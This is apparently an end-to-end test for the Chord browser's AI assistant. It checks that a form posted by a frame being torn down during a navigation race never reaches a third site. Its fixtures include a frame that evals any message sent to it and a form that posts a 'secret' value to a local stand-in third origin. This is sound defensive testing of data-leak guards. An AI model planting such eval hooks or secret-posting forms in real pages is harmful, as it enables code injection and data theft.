/**
 * #627 r5 (Fable's B, his probe kept as rows): in a tab of yours, while the assistant acts, a form posted by a frame
 * whose session is going because something above it navigates (its parent frame, or the page itself) is never sent.
 * Its Document is dropped, not carded: carded, the top's or parent's response would detach the session and send it.
 * The assistant is played by fake-claude.mjs; Linux container or CI.
 *
 * The page (localhost) has a frame of another site (127.0.0.1) that runs what it's told; a third site is 127.0.0.2.
 */
import { mkdirSync, mkdtempSync, readFileSync, rmSync } from 'node:fs';
import { createServer, type Server, type ServerResponse } from 'node:http';
import type { AddressInfo } from 'node:net';
import { tmpdir } from 'node:os';
import { join, resolve } from 'node:path';
import { _electron as electron, expect, test, type Page } from '@playwright/test';
import { GONE, dispatch, tabIdByTitle, where } from './a11y-kit';
import { failOnMainErrors, watchForMainErrors } from './main-errors';

failOnMainErrors();

const appDir = resolve(import.meta.dirname, '../..');
const fake = resolve(import.meta.dirname, 'fake-claude.mjs');
const arrived: { at: number; what: string }[] = [];
const hanging = new Map<string, ServerResponse>();
const released = new Set<string>();
const release = (id: string) => {
  released.add(id);
  const res = hanging.get(id);
  if (res && !res.writableEnded) res.end('<title>Own</title><p>late</p>');
};
let server: Server;
let O = '';

const HOST = `<title>Host</title><main>
<button onclick="go('keep')">Frame keep</button>
<button onclick="go('race')">Frame race</button>
<button onclick="go('fast')">Frame fast</button>
<button onclick="go('docrace')">Frame docrace</button>
<button onclick="go('childform')">Frame childform</button>
<button onclick="go('topform')">Frame topform</button>
<p id=log></p></main>
<script>
const own = location.origin;
const third = location.origin.replace('localhost', '127.0.0.2');
const tell = (code) => document.getElementById('f').contentWindow.postMessage(code, '*');
const post = (tag) => "fetch('/move?" + tag + "', { method: 'POST', body: 'x', keepalive: true }).catch(() => {});";
const form = (tag) => "{ const f = document.createElement('form'); f.method = 'post'; f.action = '" + third + "/move?" + tag + "'; const i = document.createElement('input'); i.name = 'secret'; i.value = 's3cret'; f.append(i); document.body.append(f); f.submit(); }";
const busy = (ms) => { const t = performance.now(); while (performance.now() - t < ms) {} };
const ops = {
  keep: () => tell(post('keep')),
  // The frame goes to a page of its own site and keeps its thread busy, so that commit waits; the page then sends it to
  // the page's own site (hanging). The first navigation commits after the second started; its document sends at once,
  // 400 ms on, 1200 ms on and 2500 ms on.
  race: () => { tell("location = '/inner2?ms=150&tag=race'; setTimeout(() => { const t = performance.now(); while (performance.now() - t < 900) {} }, 0);"); setTimeout(() => { document.getElementById('f').src = own + '/hang?id=race'; }, 450); },
  // The same, sooner: the first commit some 350 ms after the click.
  fast: () => { tell("location = '/inner2?ms=50&tag=fast'; setTimeout(() => { const t = performance.now(); while (performance.now() - t < 350) {} }, 0);"); setTimeout(() => { document.getElementById('f').src = own + '/hang?id=fast'; }, 150); },
  // The frame goes to the page's site (answered in 300 ms); the page keeps its thread busy, so that commit waits; the
  // frame's old document posts a form to a third site meanwhile.
  docrace: () => { tell("location = '" + own + "/slow?ms=300'; setTimeout(() => { " + form('docrace') + " }, 900);"); setTimeout(() => busy(3000), 150); },
};
// The frame has a frame of a third site inside it; the frame goes to the page's site (3 s); its inner frame posts a form meanwhile.
ops.childform = () => { tell("const g = document.createElement('iframe'); g.src = '" + third + "/inner'; document.body.append(g); g.onload = () => setTimeout(() => { location = '" + own + "/slow?ms=3000'; setTimeout(() => g.contentWindow.postMessage(" + JSON.stringify(form('childform')) + ", '*'), 300); }, 150);"); };
// The page leaves (4 s); the frame posts a form meanwhile.
ops.topform = () => { tell("setTimeout(() => { " + form('topform') + " }, 600);"); setTimeout(() => { location = '/slow?ms=4000&left'; }, 150); };
const go = (c) => { fetch('/mark?click-' + c); ops[c](); };
</script>`;

test.beforeAll(async () => {
  server = createServer((req, res) => {
    const url = new URL(req.url ?? '/', 'http://x');
    if (req.method === 'POST') {
      arrived.push({ at: Date.now(), what: `POST ${req.headers.host}${req.url}` });
      req.resume();
      res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' });
      res.end('<title>Done</title><p>done</p>');
      return;
    }
    if (url.pathname === '/mark') {
      arrived.push({ at: Date.now(), what: `MARK ${url.search}` });
      res.writeHead(200);
      return void res.end('ok');
    }
    if (url.pathname === '/no-content') return void (res.writeHead(204), res.end());
    res.writeHead(200, { 'content-type': 'text/html; charset=utf-8', 'cache-control': 'no-store' });
    if (url.pathname === '/inner') return void res.end(`<title>Inner</title><p>inner</p><script>addEventListener('message', (e) => { (0, eval)(String(e.data)); });</script>`);
    if (url.pathname === '/inner2') {
      const tag = url.searchParams.get('tag') ?? 'x';
      const body = `<title>Inner2</title><p>inner2</p><script>const post = (n) => fetch('/move?${tag}' + n, { method: 'POST', body: 'x', keepalive: true }).catch(() => {}); post(1); setTimeout(() => post(2), 400); setTimeout(() => post(3), 1200); setTimeout(() => post(4), 2500);</script>`;
      return void setTimeout(() => res.end(body), Number(url.searchParams.get('ms') ?? 0)).unref();
    }
    if (url.pathname === '/slow') return void setTimeout(() => res.end('<title>Own</title><p>slow</p>'), Number(url.searchParams.get('ms') ?? 0)).unref();
    if (url.pathname === '/hang') {
      const id = url.searchParams.get('id') ?? '';
      hanging.set(id, res);
      if (released.has(id)) return void res.end('<title>Own</title><p>late</p>');
      setTimeout(() => release(id), 100_000).unref();
      return;
    }
    res.end(HOST);
  });
  await new Promise<void>((d) => server.listen(0, '0.0.0.0', d));
  O = `http://localhost:${(server.address() as AddressInfo).port}`;
});
test.afterAll(() => server.close());

test('#627 r5: a form from a frame going because its parent frame, or the page, navigates: never sent, in a tab of yours (Fable’s B)', async () => {
  test.setTimeout(240_000);
  test.skip(!process.env['CI'] && !process.env['CHORD_E2E_DISPLAY'], 'Linux container or CI');
  const profile = mkdtempSync(join(tmpdir(), 'chord-e2e-'));
  const config = mkdtempSync(join(tmpdir(), 'chord-claude-'));
  mkdirSync(join(profile, 'downloads'), { recursive: true });
  const env: Record<string, string> = { ...(process.env as Record<string, string>), CHORD_USER_DATA: profile, CHORD_HOME_URL: `${O}/host`, CHORD_ASSISTANT_CLAUDE: fake, CHORD_ASSISTANT_CODEX: join(config, 'no-codex'), CLAUDE_CONFIG_DIR: config, CHORD_DOWNLOADS_DIR: join(profile, 'downloads') };
  delete env['ELECTRON_RUN_AS_NODE'];
  const app = await watchForMainErrors(await electron.launch({ chromiumSandbox: true, args: [appDir, '--no-first-run'], env, cwd: appDir }));
  try {
    const isShell = (p: Page) => p.url().startsWith('chord://shell');
    await expect.poll(() => app.windows().some(isShell), { timeout: 20000 }).toBe(true);
    const shell = app.windows().find(isShell)!;
    await shell.evaluate(() => (window as unknown as { chord: { action: { run(a: string): Promise<void> } } }).chord.action.run('assistant.toggle'));
    const panel = shell.getByRole('complementary', { name: 'Assistant' });
    await panel.getByRole('button', { name: 'Use this' }).first().click();
    await panel.getByRole('button', { name: 'Got it' }).click();
    const { windowId } = await where(shell);
    const js = (u: string, c: string) => app.evaluate(({ webContents }, [u, c]) => webContents.getAllWebContents().find((x) => x.getURL() === u)!.executeJavaScript(c, true), [u, c] as const);
    const hostTab = await tabIdByTitle(shell, 'Host');
    await dispatch(shell, { t: 'tab.activate', windowId, nodeId: hostTab });
    const turns = () => { try { return readFileSync(join(config, 'acting.jsonl'), 'utf8').trim().split('\n').length; } catch { return 0; } };
    const other = O.replace('localhost', '127.0.0.1');
    const sendCard = () => panel.getByRole('group', { name: /^Send data to / }).last();
    for (const [name, tag] of [['Frame childform', 'childform'], ['Frame topform', 'topform']] as const) {
      // A fresh page and frame (the top form leaves the host).
      // Through the address bar: your own load, so acting is on again if Chord stopped it there (GHSA-282j).
      await dispatch(shell, { t: 'tab.navigate', nodeId: hostTab, url: `${O}/host` });
      await expect.poll(() => app.evaluate(({ webContents }, u) => webContents.getAllWebContents().some((x) => x.getURL() === u), `${O}/host`)).toBe(true);
      await shell.waitForTimeout(800);
      await js(`${O}/host`, `{ document.getElementById('f')?.remove(); const f = document.createElement('iframe'); f.id = 'f'; f.src = '${other}/inner'; document.body.prepend(f); } 1`);
      await shell.waitForTimeout(1500);
      arrived.length = 0;
      const start = turns();
      const input = panel.getByRole('textbox', { name: 'Message' });
      await input.fill(`Act: ${JSON.stringify([{ tool: 'snapshot', args: { find: name } }, { tool: 'click', name }])}`);
      await input.press('Enter');
      const t0 = Date.now();
      // The site card answered; a Send data card never is: the form must never reach the third site either way.
      while (Date.now() - t0 < 9000) {
        const site = panel.getByRole('group', { name: /^Let the assistant click and type on / }).last().getByRole('button', { name: 'Allow for this chat' });
        if (await site.isVisible().catch(() => false)) { await shell.waitForTimeout(700); await site.click(GONE).catch(() => undefined); }
        await shell.waitForTimeout(150);
      }
      await shell.waitForTimeout(1000);
      const mine = arrived.filter((r) => r.what.startsWith('POST') && r.what.includes(`/move?${tag}`)).map((r) => r.what);
      console.log(`[#627 r5 assistant] ${tag}: reached ${JSON.stringify(mine)}`);
      expect(mine, tag).toEqual([]);
      const left = sendCard().getByRole('button', { name: 'Don’t', exact: true });
      if (await left.isVisible()) await left.click({ timeout: 10_000 }).catch(() => undefined);
      await expect.poll(turns, { timeout: 120_000 }).toBeGreaterThan(start);
      await shell.waitForTimeout(8000);
    }
  } finally {
    await app.close();
    rmSync(profile, { recursive: true, force: true });
    rmSync(config, { recursive: true, force: true });
  }
});
